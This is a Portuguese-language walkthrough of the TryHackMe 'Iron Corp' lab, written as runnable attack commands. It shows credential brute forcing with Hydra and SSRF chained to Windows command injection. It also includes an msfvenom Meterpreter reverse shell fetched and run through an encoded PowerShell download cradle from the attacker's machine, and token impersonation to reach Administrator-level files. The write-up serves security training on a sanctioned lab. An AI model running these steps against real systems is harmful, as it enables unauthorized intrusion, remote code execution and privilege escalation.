# Iron Corp - guia de resolução

Sala: [Iron Corp](https://tryhackme.com/room/ironcorp) · Challenge · Hard

Inicie somente a Lab Machine da sala e use a Kali local conectada à VPN. Aguarde os serviços iniciarem e substitua `<IP>` e `<KALI_IP>` pelos endereços da sessão. A sala usa o domínio `ironcorp.me`.

## 1. Serviços, DNS e área administrativa

```bash
export IP=<IP>
printf '%s\n' "$IP ironcorp.me admin.ironcorp.me internal.ironcorp.me" | sudo tee -a /etc/hosts
nmap -Pn -sC -sV -p53,135,3389,8080,11025 "$IP"
dig @"$IP" ironcorp.me AXFR
curl -i http://ironcorp.me:11025/
curl -i http://admin.ironcorp.me:11025/
```

A transferência de zona revela os hosts `admin` e `internal`. A aplicação em `admin.ironcorp.me:11025` solicita autenticação HTTP Basic. Confirme usuário e senha com uma lista pequena de nomes e uma lista de senhas apropriada ao laboratório:

```bash
hydra -l admin -P /usr/share/seclists/Passwords/Common-Credentials/best1050.txt \
  -s 11025 admin.ironcorp.me http-get / -f
```

Insira o par encontrado nos comandos seguintes. O painel autenticado tem um campo `r` que busca outra URL. Ao consultar `http://internal.ironcorp.me:11025/`, a resposta aponta para `/name.php?name=`.

## 2. SSRF e injeção de comando

O painel faz a requisição ao site interno. O valor de `name` é usado em um comando do Windows sem neutralizar `|`. Use [iron_corp_ssrf.py](scripts/iron_corp_ssrf.py) para codificar o comando dentro da URL interna e enviá-la no parâmetro externo `r`:

```bash
sudo apt install -y python3-requests
python3 scripts/iron_corp_ssrf.py --ip "$IP" --user admin \
  --password '<SENHA_HTTP>' --command 'whoami'
python3 scripts/iron_corp_ssrf.py --ip "$IP" --user admin \
  --password '<SENHA_HTTP>' \
  --command 'type C:\Users\Administrator\Desktop\user.txt'
```

O primeiro teste identifica `NT AUTHORITY\SYSTEM`. O segundo lê a flag de usuário. A flag final fica em `C:\Users\Admin\Desktop\root.txt`; a ACL desse perfil impede a leitura mesmo pela sessão inicial, por isso é necessário usar um token do usuário `Admin` já presente na máquina.

## 3. Sessão Meterpreter e token de Admin

Na Kali, gere um estágio PowerShell e abra o listener correspondente. Sirva o arquivo gerado pela rede da VPN:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=9002 \
  -f psh -o iron.ps1
python3 -m http.server 8000
```

Em outro terminal:

```bash
msfconsole -q -x 'use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST <KALI_IP>; set LPORT 9002; set ExitOnSession false; run -j'
```

Codifique o comando de download em UTF-16LE, exigido por `-EncodedCommand`, e execute-o pelo mesmo parâmetro vulnerável:

```bash
PS="IEX (New-Object Net.WebClient).DownloadString('http://<KALI_IP>:8000/iron.ps1')"
B64=$(printf '%s' "$PS" | iconv -t UTF-16LE | base64 -w0)
python3 scripts/iron_corp_ssrf.py --ip "$IP" --user admin \
  --password '<SENHA_HTTP>' \
  --command "powershell.exe -NoP -NonI -W Hidden -EncodedCommand $B64"
```

Na sessão Meterpreter, liste e assuma o token de delegação `WIN-<HOST>\Admin` mostrado na sua instância. Depois abra uma shell e leia a flag:

```text
use incognito
list_tokens -u
impersonate_token "WIN-<HOST>\\Admin"
shell
whoami
type C:\Users\Admin\Desktop\root.txt
```

Se a shell ainda mostrar a identidade anterior, confira o nome exato do token e repita a seleção. Envie as duas respostas e encerre a Lab Machine. Apague o estágio `iron.ps1` depois de usá-lo.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | user.txt | `thm...` |
| - | 2 | root.txt | `thm...` |

## Arquivos auxiliares

| Arquivo | Finalidade |
| --- | --- |
| [iron_corp_ssrf.py](scripts/iron_corp_ssrf.py) | Codifica e envia comandos ao serviço interno por meio do campo `r` do painel autenticado. |
